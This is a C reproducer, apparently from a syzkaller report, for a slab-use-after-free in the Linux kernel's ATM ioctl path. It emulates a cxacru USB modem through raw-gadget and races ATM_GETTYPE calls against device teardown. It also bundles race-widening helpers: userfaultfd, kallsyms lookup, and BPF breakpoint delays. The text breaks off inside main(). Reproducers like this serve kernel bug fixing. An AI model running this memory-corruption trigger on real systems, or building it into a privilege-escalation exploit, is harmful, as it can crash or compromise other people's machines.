// https://syzkaller.appspot.com/bug?id=1f43c6570b55a477dfa34f407afd1c20d584e0dd
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdatomic.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <endian.h>
#include <sched.h>
#include <time.h>
#include <limits.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <linux/atm.h>
#include <linux/atmdev.h>
#include <linux/usb/ch9.h>
#include <linux/usb/raw_gadget.h>

// Copyright 2026 syzkaller project authors. All rights reserved.
// Use of this source code is governed by Apache 2 LICENSE that can be found in the LICENSE file.

// IMPORTANT: Do not copy the macros or definitions below directly into your reproducer.
// Instead, add the following line to your reproducer:
// #include "race_toolkit.h"

// --- Race Condition Toolkit ---
// Macros and snippets for CPU pinning, memory barriers, and userfaultfd.

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/bpf.h>
#include <linux/futex.h>
#include <linux/hw_breakpoint.h>
#include <linux/perf_event.h>
#include <linux/userfaultfd.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

// Unbuffered I/O: Ensure logs are written immediately.
#define SETUP_UNBUFFERED_IO() setvbuf(stdout, NULL, _IONBF, 0)

// CPU Pinning: Pin the current thread to a specific CPU core.
#define PIN_TO_CPU(cpu)                                                \
	do {                                                           \
		cpu_set_t mask;                                        \
		CPU_ZERO(&mask);                                       \
		CPU_SET(cpu, &mask);                                   \
		if (sched_setaffinity(0, sizeof(mask), &mask) == -1) { \
			perror("sched_setaffinity");                   \
		}                                                      \
	} while (0)

// Memory Barrier: Ensure memory ordering.
#define MB() __atomic_thread_fence(__ATOMIC_SEQ_CST)

// Spin-wait Barrier: Wait until a memory location has a specific value.
// Best for tight race windows (low latency, no context switches).
#define WAIT_ON(addr, val)                                               \
	do {                                                             \
		while (__atomic_load_n(addr, __ATOMIC_ACQUIRE) != (val)) \
			;                                                \
	} while (0)

// Signal: Set a memory location to a specific value to release a WAIT_ON.
#define SIGNAL(addr, val) __atomic_store_n(addr, val, __ATOMIC_RELEASE)

// --- Timing Primitives ---
// Robust timing loops in VM environments (using CLOCK_MONOTONIC to avoid time(NULL) jumps).

static inline double timer_elapsed_sec(struct timespec* start)
{
	struct timespec now;
	if (clock_gettime(CLOCK_MONOTONIC, &now) == -1) {
		perror("clock_gettime(CLOCK_MONOTONIC) elapsed");
		exit(1);
	}
	return (double)(now.tv_sec - start->tv_sec) + (double)(now.tv_nsec - start->tv_nsec) / 1e9;
}

// Initialize a monotonic timer variable.
#define TIMER_START(t)                                          \
	struct timespec t;                                      \
	if (clock_gettime(CLOCK_MONOTONIC, &t) == -1) {         \
		perror("clock_gettime(CLOCK_MONOTONIC) start"); \
		exit(1);                                        \
	}

// Check if the elapsed time since 't' is less than 'sec' seconds.
#define TIMER_NOT_EXPIRED(t, sec) (timer_elapsed_sec(&(t)) < (double)(sec))

// Futex-based Event: Shared with syzkaller executor.
// Best for general synchronization or longer waits to save CPU.
typedef struct {
	int state;
} event_t;

static void event_init(event_t* ev)
{
	ev->state = 0;
}
static void event_reset(event_t* ev)
{
	ev->state = 0;
}

static void event_set(event_t* ev)
{
	if (__atomic_load_n(&ev->state, __ATOMIC_ACQUIRE)) {
		fprintf(stderr, "event already set\n");
		exit(1);
	}
	__atomic_store_n(&ev->state, 1, __ATOMIC_RELEASE);
	syscall(SYS_futex, &ev->state, FUTEX_WAKE | FUTEX_PRIVATE_FLAG, 1000000);
}

static void event_wait(event_t* ev)
{
	while (!__atomic_load_n(&ev->state, __ATOMIC_ACQUIRE))
		syscall(SYS_futex, &ev->state, FUTEX_WAIT | FUTEX_PRIVATE_FLAG, 0, 0);
}

// userfaultfd setup: Register a memory range for page fault handling.
static int setup_uffd(void* addr, size_t len)
{
	int uffd = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
	if (uffd == -1)
		return -1;
	struct uffdio_api api = {.api = UFFD_API, .features = 0};
	if (ioctl(uffd, UFFDIO_API, &api) == -1) {
		close(uffd);
		return -1;
	}
	struct uffdio_register reg = {
	    .range = {.start = (uintptr_t)addr, .len = len},
	    .mode = UFFDIO_REGISTER_MODE_MISSING};
	if (ioctl(uffd, UFFDIO_REGISTER, &reg) == -1) {
		close(uffd);
		return -1;
	}
	return uffd;
}

// Lookup a kernel symbol (optionally "sym+0xoffset") via /proc/kallsyms.
static inline uint64_t kallsyms_lookup(const char* spec)
{
	size_t n = strcspn(spec, "+");
	char sym[128];
	if (n == 0 || n >= sizeof(sym))
		return 0;
	memcpy(sym, spec, n);
	sym[n] = '\0';
	uint64_t offset = spec[n] == '+' ? strtoull(spec + n + 1, NULL, 0) : 0;
	FILE* f = fopen("/proc/kallsyms", "r");
	if (!f)
		return 0;
	uint64_t addr = 0;
	char line[512];
	while (fgets(line, sizeof(line), f)) {
		unsigned long long a;
		char name[128];
		if (sscanf(line, "%llx %*c %127s", &a, name) == 2 && a != 0 && strcmp(name, sym) == 0) {
			addr = (uint64_t)a + offset;
			break;
		}
	}
	fclose(f);
	return addr;
}

// Hardware breakpoint delay injector: opens a PERF_TYPE_BREAKPOINT on (pid, addr) and
// attaches a bounded BPF_PROG_TYPE_PERF_EVENT loop that stalls inside the #DB handler for
// delay_us microseconds (capped by the 32768-iteration loop bound, ~1-3 ms per hit in VMs).
// Returns the perf_event fd (close it to detach), or -1 on error.
// Call with pid=0 in main() before pthread_create() so all threads inherit the breakpoint.
// Note: HW_BREAKPOINT_RW / HW_BREAKPOINT_W work on kernel data addresses even when
// CONFIG_KPROBES=n; HW_BREAKPOINT_X requires CONFIG_KPROBES=y for kernel text addresses.
static inline int setup_delay_bp(pid_t pid, uint64_t addr, uint32_t bp_type, uint64_t bp_len, uint32_t delay_us)
{
	uint64_t klong = (addr > 0xffffffffULL || sizeof(long) == 8) ? sizeof(uint64_t) : sizeof(long);
	struct perf_event_attr pe = {
	    .type = PERF_TYPE_BREAKPOINT,
	    .size = sizeof(pe),
	    .bp_type = bp_type,
	    .bp_addr = addr,
	    .bp_len = (bp_type == HW_BREAKPOINT_X) ? klong : bp_len,
	    .sample_period = 1,
	    .disabled = 1,
	    .inherit = 1,
	    .inherit_thread = 1,
	    .remove_on_exec = 1,
	};
	int pfd = syscall(__NR_perf_event_open, &pe, pid, -1, -1, PERF_FLAG_FD_CLOEXEC);
	if (pfd == -1)
		return -1;

	struct bpf_insn insns[] = {
	    // R0 = bpf_ktime_get_ns(); R6 = R0; R7 = 32768 (bounded loop limit);
	    // zero-extend uint32_t delay_us via 32-bit MOV then multiply by 1000 to avoid signed .imm overflow.
	    {.code = BPF_JMP | BPF_CALL, .imm = BPF_FUNC_ktime_get_ns},
	    {.code = BPF_ALU64 | BPF_MOV | BPF_X, .dst_reg = BPF_REG_6, .src_reg = BPF_REG_0},
	    {.code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = BPF_REG_7, .imm = 32768},
	    {.code = BPF_ALU | BPF_MOV | BPF_K, .dst_reg = BPF_REG_8, .imm = (int32_t)delay_us},
	    {.code = BPF_ALU64 | BPF_MUL | BPF_K, .dst_reg = BPF_REG_8, .imm = 1000},
	    // loop: if (R7 == 0) goto exit (+4); R7 -= 1;
	    {.code = BPF_JMP | BPF_JEQ | BPF_K, .dst_reg = BPF_REG_7, .off = 4, .imm = 0},
	    {.code = BPF_ALU64 | BPF_SUB | BPF_K, .dst_reg = BPF_REG_7, .imm = 1},
	    // R0 = bpf_ktime_get_ns() - R6; if (R0 < R8) goto loop (-5);
	    {.code = BPF_JMP | BPF_CALL, .imm = BPF_FUNC_ktime_get_ns},
	    {.code = BPF_ALU64 | BPF_SUB | BPF_X, .dst_reg = BPF_REG_0, .src_reg = BPF_REG_6},
	    {.code = BPF_JMP | BPF_JLT | BPF_X, .dst_reg = BPF_REG_0, .src_reg = BPF_REG_8, .off = -5},
	    // exit: R0 = 0; exit
	    {.code = BPF_ALU64 | BPF_MOV | BPF_K, .dst_reg = BPF_REG_0, .imm = 0},
	    {.code = BPF_JMP | BPF_EXIT},
	};
	union bpf_attr attr = {
	    .prog_type = BPF_PROG_TYPE_PERF_EVENT,
	    .insn_cnt = sizeof(insns) / sizeof(insns[0]),
	    .insns = (uintptr_t)insns,
	    .license = (uintptr_t)"GPL",
	};
	int bfd = syscall(__NR_bpf, BPF_PROG_LOAD, &attr, sizeof(attr));
	if (bfd == -1) {
		close(pfd);
		return -1;
	}
	int ok = ioctl(pfd, PERF_EVENT_IOC_SET_BPF, bfd) == 0 &&
		 ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0) == 0;
	close(bfd);
	if (!ok) {
		close(pfd);
		return -1;
	}
	return pfd;
}

// --- Guidance on Usage ---
// 1. Use WAIT_ON/SIGNAL for tight race conditions to avoid scheduling overhead.
// 2. Use event_t (futexes) for general coordination or when waiting for longer periods.
// 3. Always use PIN_TO_CPU to increase race probability on multi-core systems.
// 4. Use setup_uffd to register a memory range for page fault handling, or setup_delay_bp
//    (with kallsyms_lookup) to inject targeted hardware-breakpoint delays on kernel accesses.
// 5. Call SETUP_UNBUFFERED_IO() at the start of main() to ensure that logs are printed
//    immediately. This is essential for understanding the exact interleaving of events
//    when debugging race conditions.
// 6. For timing-based loops (e.g., running a race for 10 seconds), do NOT use time(NULL)
//    or loops relying on real-time clocks, as VM clocks are highly unreliable and can fail or drift.
//    Instead, use the robust monotonic timing primitives TIMER_START and TIMER_NOT_EXPIRED:
//        TIMER_START(start);
//        while (TIMER_NOT_EXPIRED(start, 10.0)) {
//            // Your race logic here
//        }


#ifndef AF_ATMPVC
#define AF_ATMPVC 8
#endif
#ifndef PF_ATMPVC
#define PF_ATMPVC AF_ATMPVC
#endif

#if defined(__BYTE_ORDER__) && defined(__ORDER_LITTLE_ENDIAN__) && __BYTE_ORDER__ == __ORDER_LITTLE_ENDIAN__
#define CONST_HTOLE16(x) ((uint16_t)(x))
#else
#define CONST_HTOLE16(x) ((uint16_t)((((uint16_t)(x) & 0x00ffU) << 8) | (((uint16_t)(x) & 0xff00U) >> 8)))
#endif

#define NUM_IOCTL_THREADS 24

static _Atomic int global_running = 1;
static _Atomic int probe_epoch = 0;
static _Atomic int probe_active = 0;
static _Atomic int target_dev_num = 0;
static _Atomic unsigned long ok_ioctls = 0;

static volatile int iter_running = 0;
static volatile int configured = 0;
static volatile int iter_done = 0;

static volatile int ep_in_handle = -1;
static volatile int ep_out_handle = -1;

/* USB Descriptors matching Conexant AccessRunner ADSL modem (cxacru) */
static struct usb_device_descriptor dev_desc = {
	.bLength = sizeof(struct usb_device_descriptor),
	.bDescriptorType = USB_DT_DEVICE,
	.bcdUSB = CONST_HTOLE16(0x0200),
	.bDeviceClass = 0,
	.bDeviceSubClass = 0,
	.bDeviceProtocol = 0,
	.bMaxPacketSize0 = 64,
	.idVendor = CONST_HTOLE16(0x0572),
	.idProduct = CONST_HTOLE16(0xcafe),
	.bcdDevice = CONST_HTOLE16(0x0100),
	.iManufacturer = 0,
	.iProduct = 1,
	.iSerialNumber = 0,
	.bNumConfigurations = 1,
};

static uint8_t str0[] = { 4, USB_DT_STRING, 0x09, 0x04 };

static uint8_t str1[] = {
	14, USB_DT_STRING,
	'c', 0, 'x', 0, 'a', 0, 'c', 0, 'r', 0, 'u', 0
};

struct full_config_desc {
	struct usb_config_descriptor config;
	struct usb_interface_descriptor intf;
	struct usb_endpoint_descriptor ep_cmd_in;
	struct usb_endpoint_descriptor ep_cmd_out;
	struct usb_endpoint_descriptor ep_data_in;
	struct usb_endpoint_descriptor ep_data_out;
} __attribute__((packed));

static struct full_config_desc full_config = {
	.config = {
		.bLength = sizeof(struct usb_config_descriptor),
		.bDescriptorType = USB_DT_CONFIG,
		.wTotalLength = CONST_HTOLE16(sizeof(struct full_config_desc)),
		.bNumInterfaces = 1,
		.bConfigurationValue = 1,
		.iConfiguration = 0,
		.bmAttributes = 0x80,
		.bMaxPower = 50,
	},
	.intf = {
		.bLength = sizeof(struct usb_interface_descriptor),
		.bDescriptorType = USB_DT_INTERFACE,
		.bInterfaceNumber = 0,
		.bAlternateSetting = 0,
		.bNumEndpoints = 4,
		.bInterfaceClass = 0xff,
		.bInterfaceSubClass = 0x00,
		.bInterfaceProtocol = 0x00,
		.iInterface = 0,
	},
	.ep_cmd_in = {
		.bLength = sizeof(struct usb_endpoint_descriptor),
		.bDescriptorType = USB_DT_ENDPOINT,
		.bEndpointAddress = 0x81,
		.bmAttributes = USB_ENDPOINT_XFER_BULK,
		.wMaxPacketSize = CONST_HTOLE16(512),
		.bInterval = 0,
	},
	.ep_cmd_out = {
		.bLength = sizeof(struct usb_endpoint_descriptor),
		.bDescriptorType = USB_DT_ENDPOINT,
		.bEndpointAddress = 0x01,
		.bmAttributes = USB_ENDPOINT_XFER_BULK,
		.wMaxPacketSize = CONST_HTOLE16(512),
		.bInterval = 0,
	},
	.ep_data_in = {
		.bLength = sizeof(struct usb_endpoint_descriptor),
		.bDescriptorType = USB_DT_ENDPOINT,
		.bEndpointAddress = 0x82,
		.bmAttributes = USB_ENDPOINT_XFER_BULK,
		.wMaxPacketSize = CONST_HTOLE16(512),
		.bInterval = 0,
	},
	.ep_data_out = {
		.bLength = sizeof(struct usb_endpoint_descriptor),
		.bDescriptorType = USB_DT_ENDPOINT,
		.bEndpointAddress = 0x02,
		.bmAttributes = USB_ENDPOINT_XFER_BULK,
		.wMaxPacketSize = CONST_HTOLE16(512),
		.bInterval = 0,
	},
};

static void sig_handler(int sig)
{
	(void)sig;
}

struct ep0_io_buf {
	struct usb_raw_ep_io io;
	uint8_t buf[256];
};

static int ep0_respond(int fd, bool is_in, const void *data, size_t len)
{
	struct ep0_io_buf req;
	memset(&req, 0, sizeof(req));
	req.io.ep = 0;
	req.io.flags = 0;
	req.io.length = len;
	if (len > 0 && data) {
		if (len > sizeof(req.buf))
			len = sizeof(req.buf);
		memcpy(req.buf, data, len);
	}

	if (is_in)
		return ioctl(fd, USB_RAW_IOCTL_EP0_WRITE, &req.io);
	else
		return ioctl(fd, USB_RAW_IOCTL_EP0_READ, &req.io);
}

static void *ep0_worker(void *arg)
{
	int fd = *(int *)arg;
	struct {
		struct usb_raw_event event;
		uint8_t data[256];
	} ev;

	while (__atomic_load_n(&iter_running, __ATOMIC_ACQUIRE)) {
		memset(&ev, 0, sizeof(ev));
		ev.event.length = sizeof(ev.data);

		int ret = ioctl(fd, USB_RAW_IOCTL_EVENT_FETCH, &ev.event);
		if (ret < 0) {
			if (errno == EINTR) {
				if (!__atomic_load_n(&iter_running, __ATOMIC_ACQUIRE))
					break;
				continue;
			}
			break;
		}

		if (ev.event.type == USB_RAW_EVENT_CONNECT) {
			/* UDC connect event */
		} else if (ev.event.type == USB_RAW_EVENT_CONTROL) {
			struct usb_ctrlrequest *ctrl = (struct usb_ctrlrequest *)ev.event.data;
			uint8_t req_type = ctrl->bRequestType & USB_TYPE_MASK;
			uint8_t bRequest = ctrl->bRequest;
			uint16_t wValue = le16toh(ctrl->wValue);
			uint16_t wLength = le16toh(ctrl->wLength);
			bool is_in = (ctrl->bRequestType & USB_DIR_IN) && (wLength > 0);

			if (req_type == USB_TYPE_STANDARD) {
				if (bRequest == USB_REQ_GET_DESCRIPTOR) {
					uint8_t desc_type = wValue >> 8;
					uint8_t desc_idx = wValue & 0xff;

					if (desc_type == USB_DT_DEVICE) {
						size_t to_send = sizeof(dev_desc);
						if (to_send > wLength)
							to_send = wLength;
						ep0_respond(fd, is_in, &dev_desc, to_send);
					} else if (desc_type == USB_DT_CONFIG) {
						size_t to_send = sizeof(full_config);
						if (to_send > wLength)
							to_send = wLength;
						ep0_respond(fd, is_in, &full_config, to_send);
					} else if (desc_type == USB_DT_STRING) {
						if (desc_idx == 0) {
							size_t to_send = sizeof(str0);
							if (to_send > wLength)
								to_send = wLength;
							ep0_respond(fd, is_in, str0, to_send);
						} else if (desc_idx == 1) {
							size_t to_send = sizeof(str1);
							if (to_send > wLength)
								to_send = wLength;
							ep0_respond(fd, is_in, str1, to_send);
						} else {
							ioctl(fd, USB_RAW_IOCTL_EP0_STALL, 0);
						}
					} else {
						ioctl(fd, USB_RAW_IOCTL_EP0_STALL, 0);
					}
				} else if (bRequest == USB_REQ_SET_ADDRESS) {
					ep0_respond(fd, is_in, NULL, 0);
				} else if (bRequest == USB_REQ_SET_CONFIGURATION) {
					if (wValue == 1) {
						int h_cmd_in = ioctl(fd, USB_RAW_IOCTL_EP_ENABLE, &full_config.ep_cmd_in);
						int h_cmd_out = ioctl(fd, USB_RAW_IOCTL_EP_ENABLE, &full_config.ep_cmd_out);
						int h_data_in = ioctl(fd, USB_RAW_IOCTL_EP_ENABLE, &full_config.ep_data_in);
						int h_data_out = ioctl(fd, USB_RAW_IOCTL_EP_ENABLE, &full_config.ep_data_out);
						if (h_cmd_in < 0 || h_cmd_out < 0 || h_data_in < 0 || h_data_out < 0) {
							printf("[-] USB_RAW_IOCTL_EP_ENABLE failed: %s\n", strerror(errno));
						} else {
							ioctl(fd, USB_RAW_IOCTL_CONFIGURE, 0);
							__atomic_store_n(&ep_in_handle, h_cmd_in, __ATOMIC_RELEASE);
							__atomic_store_n(&ep_out_handle, h_cmd_out, __ATOMIC_RELEASE);
							__atomic_store_n(&configured, 1, __ATOMIC_RELEASE);
						}
					}
					ep0_respond(fd, is_in, NULL, 0);
				} else if (bRequest == USB_REQ_SET_INTERFACE) {
					ep0_respond(fd, is_in, NULL, 0);
				} else if (bRequest == USB_REQ_GET_STATUS) {
					uint16_t status = 0;
					ep0_respond(fd, is_in, &status, sizeof(status));
				} else {
					if (is_in)
						ioctl(fd, USB_RAW_IOCTL_EP0_STALL, 0);
					else
						ep0_respond(fd, is_in, NULL, 0);
				}
			} else {
				if (is_in)
					ioctl(fd, USB_RAW_IOCTL_EP0_STALL, 0);
				else
					ep0_respond(fd, is_in, NULL, 0);
			}
		}
	}
	return NULL;
}

static void *ep_io_worker(void *arg)
{
	int fd = *(int *)arg;

	struct {
		struct usb_raw_ep_io io;
		uint8_t data[64];
	} read_req;

	struct {
		struct usb_raw_ep_io io;
		uint8_t data[64];
	} write_req;

	struct timespec t_conf;
	clock_gettime(CLOCK_MONOTONIC, &t_conf);
	while (!__atomic_load_n(&configured, __ATOMIC_ACQUIRE)) {
		if (!__atomic_load_n(&iter_running, __ATOMIC_ACQUIRE))
			return NULL;
		if (timer_elapsed_sec(&t_conf) > 1.5)
			return NULL;
		usleep(100);
	}

	int in_h = __atomic_load_n(&ep_in_handle, __ATOMIC_ACQUIRE);
	int out_h = __atomic_load_n(&ep_out_handle, __ATOMIC_ACQUIRE);

	while (__atomic_load_n(&iter_running, __ATOMIC_ACQUIRE)) {
		memset(&read_req, 0, sizeof(read_req));
		read_req.io.ep = out_h;
		read_req.io.length = 64;

		int rlen = ioctl(fd, USB_RAW_IOCTL_EP_READ, &read_req.io);
		if (rlen < 0) {
			if (!__atomic_load_n(&iter_running, __ATOMIC_ACQUIRE))
				break;
			if (errno == EINTR)
				continue;
			break;
		}

		uint8_t cmd = read_req.data[0];
		if (cmd == 0x90) {
			/* CM_REQUEST_CARD_GET_STATUS: Return success so UDSL_SKIP_HEAVY_INIT is set */
			memset(&write_req, 0, sizeof(write_req));
			write_req.io.ep = in_h;
			write_req.io.length = 64;
			write_req.data[0] = 0x90;
			write_req.data[1] = 0x01; /* CM_STATUS_SUCCESS */
			int wret = ioctl(fd, USB_RAW_IOCTL_EP_WRITE, &write_req.io);
			if (wret < 0) {
				printf("[-] ep_io_worker: USB_RAW_IOCTL_EP_WRITE (cmd 0x90) failed: %s\n", strerror(errno));
				break;
			}
		} else if (cmd == 0x91) {
			/* CM_REQUEST_CARD_GET_MAC_ADDRESS: atm_dev is now registered in atm_devs.
			 * Query ATM_GETNAMES without triggering request_module() to obtain the device number. */
			int ctrl_atm_fd = socket(PF_ATMPVC, SOCK_DGRAM, 0);
			if (ctrl_atm_fd >= 0) {
				int dev_nums[16];
				struct atm_iobuf iobuf;
				int found = 0;
				for (int retry = 0; retry < 10; retry++) {
					iobuf.length = sizeof(dev_nums);
					iobuf.buffer = dev_nums;
					if (ioctl(ctrl_atm_fd, ATM_GETNAMES, &iobuf) == 0 &&
					    iobuf.length >= (int)sizeof(int)) {
						atomic_store_explicit(&target_dev_num, dev_nums[0], memory_order_relaxed);
						found = 1;
						break;
					}
					usleep(1000);
				}
				if (!found) {
					atomic_store_explicit(&target_dev_num, 0, memory_order_relaxed);
				}
				close(ctrl_atm_fd);
			} else {
				atomic_store_explicit(&target_dev_num, 0, memory_order_relaxed);
			}

			/* Activate and wake all racing ioctl threads simultaneously */
			atomic_store_explicit(&probe_active, 1, memory_order_release);
			atomic_fetch_add_explicit(&probe_epoch, 1, memory_order_release);
			syscall(SYS_futex, (int *)&probe_epoch, FUTEX_WAKE, INT_MAX, NULL, NULL, 0);

			/* Pre-reply hold (30 ms): ensures all racing threads are actively executing
			 * ATM_GETTYPE inside atm_dev_ioctl() before deregistration begins */
			usleep(30000);

			/* Send the 0x91 error reply: cxacru_atm_start fails -> atm_dev_deregister + kfree */
			memset(&write_req, 0, sizeof(write_req));
			write_req.io.ep = in_h;
			write_req.io.length = 64;
			write_req.data[0] = 0x91;
			write_req.data[1] = 0x02; /* CM_STATUS_ERROR */
			int wret = ioctl(fd, USB_RAW_IOCTL_EP_WRITE, &write_req.io);
			if (wret < 0) {
				printf("[-] ep_io_worker: USB_RAW_IOCTL_EP_WRITE (cmd 0x91) failed: %s\n", strerror(errno));
			}

			/* Post-reply teardown wait: poll ATM_GETNAMES every 1ms (up to 150ms)
			 * until device is unlinked from atm_devs */
			ctrl_atm_fd = socket(PF_ATMPVC, SOCK_DGRAM, 0);
			if (ctrl_atm_fd >= 0) {
				int dev_nums[16];
				struct atm_iobuf iobuf;
				for (int wait_ms = 0; wait_ms < 150; wait_ms++) {
					iobuf.length = sizeof(dev_nums);
					iobuf.buffer = dev_nums;
					if (ioctl(ctrl_atm_fd, ATM_GETNAMES, &iobuf) == 0 && iobuf.length == 0) {
						break;
					}
					usleep(1000);
				}
				close(ctrl_atm_fd);
			} else {
				usleep(50000);
			}

			atomic_store_explicit(&probe_active, 0, memory_order_release);
			/* Additional sleep so cxacru_unbind() and kfree(instance) finish cleanly */
			usleep(40000);
			SIGNAL(&iter_done, 1);
			break;
		}
	}
	return NULL;
}

static void *ioctl_worker(void *arg)
{
	int cpu = (int)(intptr_t)arg;
	if (cpu >= 0)
		PIN_TO_CPU(cpu);

	int atm_fd = socket(PF_ATMPVC, SOCK_DGRAM, 0);
	if (atm_fd < 0) {
		printf("[-] ioctl_worker (CPU %d): socket(PF_ATMPVC) failed: %s\n", cpu, strerror(errno));
		return NULL;
	}

	char buf[128];
	int last_epoch = 0;

	while (atomic_load_explicit(&global_running, memory_order_relaxed)) {
		int current_epoch = atomic_load_explicit(&probe_epoch, memory_order_acquire);
		if (current_epoch == last_epoch || !atomic_load_explicit(&probe_active, memory_order_acquire)) {
			struct timespec ts = { .tv_sec = 0, .tv_nsec = 100000000 }; /* 100ms timeout */
			syscall(SYS_futex, (int *)&probe_epoch, FUTEX_WAIT, current_epoch, &ts, NULL, 0);
			continue;
		}

		last_epoch = current_epoch;
		int num = atomic_load_explicit(&target_dev_num, memory_order_relaxed);
		struct atmif_sioc sioc = {
			.number = num,
			.length = sizeof(buf),
			.arg = buf,
		};

		while (atomic_load_explicit(&global_running, memory_order_relaxed) &&
		       atomic_load_explicit(&probe_active, memory_order_relaxed)) {
			if (ioctl(atm_fd, ATM_GETTYPE, &sioc) == 0) {
				atomic_fetch_add_explicit(&ok_ioctls, 1, memory_order_relaxed);
			} else if (errno == ENODEV) {
				/* Device was unlinked by list_del() in atm_dev_deregister().
				 * Immediately stop racing threads to avoid stalling inside request_module(). */
				atomic_store_explicit(&probe_active, 0, memory_order_release);
				break;
			}
		}
	}

	if (close(atm_fd) < 0) {
		printf("[-] ioctl_worker: close(atm_fd) failed: %s\n", strerror(errno));
	}
	return NULL;
}

static int open_and_init_raw_gadget(int udc_index)
{
	int fd = open("/dev/raw-gadget", O_RDWR);
	if (fd < 0) {
		return -1;
	}

	struct usb_raw_init init;
	memset(&init, 0, sizeof(init));
	strcpy((char *)init.driver_name, "dummy_udc");
	snprintf((char *)init.device_name, sizeof(init.device_name), "dummy_udc.%d", udc_index);
	init.speed = USB_SPEED_HIGH;

	int ret = ioctl(fd, USB_RAW_IOCTL_INIT, &init);
	if (ret < 0) {
		close(fd);
		return -1;
	}

	ret = ioctl(fd, USB_RAW_IOCTL_RUN, 0);
	if (ret < 0) {
		close(fd);
		return -1;
	}

	return fd;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[*] Reproducer starting for atm_dev_ioctl slab-use-after-free...\n");

	int probe_sock = socket(PF_ATMPVC, SOCK_DGRAM, 0);
	if (probe_sock < 0) {
		printf("[-] socket(PF_ATMPVC, SOCK_DGRAM, 0) failed: %s\n", strerror(errno));
		exit(1);
	}
	printf("[+] socket(PF_ATMPVC, SOCK_DGRAM, 0) successful.\n");
	if (close(probe_sock) < 0) {
		printf("[-] close(probe_sock) failed: %s\n", strerror(errno));
		exit(1);
	}

	int raw_probe = open("/dev/raw-gadget", O_RDWR);
	if (raw_probe < 0) {
		printf("[-] open(/dev/raw-gadget) failed: %s\n", strerror(errno));
		exit(1);
	}
	printf("[+] open(/dev/raw-gadget) successful.\n");
	if (close(raw_probe) < 0) {
		printf("[-] close(raw_probe) failed: %s\n", strerror(errno));
		exit(1);
	}

	struct sigaction sa;
	memset(&sa, 0, sizeof(sa));
	sa.sa_handler = sig_handler;
	if (sigaction(SIGUSR1, &sa, NULL) < 0) {
		printf("[-] sigaction(SIGUSR1) failed: %s\n", strerror(errno));
		exit(1);
	}
	printf("[+] SIGUSR1 handler registered successfully.\n");

	int num_cpus = sysconf(_SC_NPROCESSORS_ONLN);
	if (num_cpus < 1)
		num_cpus = 1;
	printf("[+] Detected %d online CPU core(s).\n", num_cpus);

	pthread_t ioctl_tids[NUM_IOCTL_THREADS];
	for (int i = 0; i < NUM_IOCTL_THREADS; i++) {
		int target_cpu = (num_cpus > 1) ? (i % num_cpus) : 0;
		if (pthread_create(&ioctl_tids[i], NULL, ioctl_worker, (void *)(intptr_t)target_cpu) != 0) {
			printf("[-] pthread_create(ioctl_worker %d) failed: %s\n", i, strerror(errno));
			exit(1);
		}
	}
	printf("[+] Spawned %d ioctl racing threads across CPU cores.\n", NUM_IOCTL_THREADS);

	PIN_TO_CPU(0);
	printf("[+] Main/gadget thread pinned to CPU 0.\n");

	TIMER_START(total_timer);
	int current_udc = 0;
	int iter = 0;

	printf("[*] Entering race reproduction loop (target: 40.0s)...\n");

	while (TIMER_NOT_EXPIRED(total_timer, 40.0)) {
		iter++;

		int raw_fd = -1;
		for (int attempt = 0; attempt < 32; attempt++) {
			int idx = (current_udc + attempt) % 32;
			raw_fd = open_and_init_raw_gadget(idx);
			if (raw_fd >= 0) {
				current_udc = (idx + 1) % 32;
				break;
			}
		}

		if (raw_fd < 0) {
			printf("[-] Could not bind raw-gadget to any dummy_udc (0..31)\n");
			usleep(50000);
			continue;
		}

		__atomic_store_n(&configured, 0, __ATOMIC_RELEASE);
		__atomic_store_n(&iter_running, 1, __ATOMIC_RELEASE);
		__atomic_store_n(&iter_done, 0, __ATOMIC_RELEASE);

		pthread_t ep0_tid, ep_io_tid;
		if (pthread_create(&ep0_tid, NULL, ep0_worker, &raw_fd) != 0) {
			printf("[-] pthread_create(ep0_worker) failed: %s\n", strerror(errno));
			close(raw_fd);
			exit(1);
		}
		if (pthread_create(&ep_io_tid, NULL, ep_io_worker, &raw_fd) != 0) {
			printf("[-] pthread_create(ep_io_worker) failed: %s\n", strerror(errno));
			__atomic_store_n(&iter_running, 0, __ATOMIC_RELEASE);
			pthread_kill(ep0_tid, SIGUSR1);
			pthread_join(ep0_tid, NULL);
			close(raw_fd);
			exit(1);
		}

		struct timespec t_it;
		clock_gettime(CLOCK_MONOTONIC, &t_it);
		while (!__atomic_load_n(&iter_done, __ATOMIC_ACQUIRE)) {
			if (timer_elapsed_sec(&t_it) > 1.5)
				break;
			usleep(500);
		}

		__atomic_store_n(&iter_running, 0, __ATOMIC_RELEASE);
		pthread_kill(ep0_tid, SIGUSR1);
		pthread_kill(ep_io_tid, SIGUSR1);
		pthread_join(ep_io_tid, NULL);
		pthread_join(ep0_tid, NULL);

		if (close(raw_fd) < 0) {
			printf("[-] close(raw_fd) failed: %s\n", strerror(errno));
		}

		if (iter % 10 == 0) {
			printf("[*] Completed %d race iterations (elapsed: %.1fs, successful ioctls: %lu)\n",
			       iter, timer_elapsed_sec(&total_timer),
			       (unsigned long)atomic_load_explicit(&ok_ioctls, memory_order_relaxed));
		}

		/* Delay between iterations to allow USB stack state cleanup */
		usleep(10000);
	}

	printf("[*] Reproduction loop ended. Cleaning up worker threads...\n");
	atomic_store_explicit(&global_running, 0, memory_order_release);
	atomic_store_explicit(&probe_active, 0, memory_order_release);
	atomic_fetch_add_explicit(&probe_epoch, 1, memory_order_release);
	syscall(SYS_futex, (int *)&probe_epoch, FUTEX_WAKE, INT_MAX, NULL, NULL, 0);

	for (int i = 0; i < NUM_IOCTL_THREADS; i++) {
		pthread_join(ioctl_tids[i], NULL);
	}

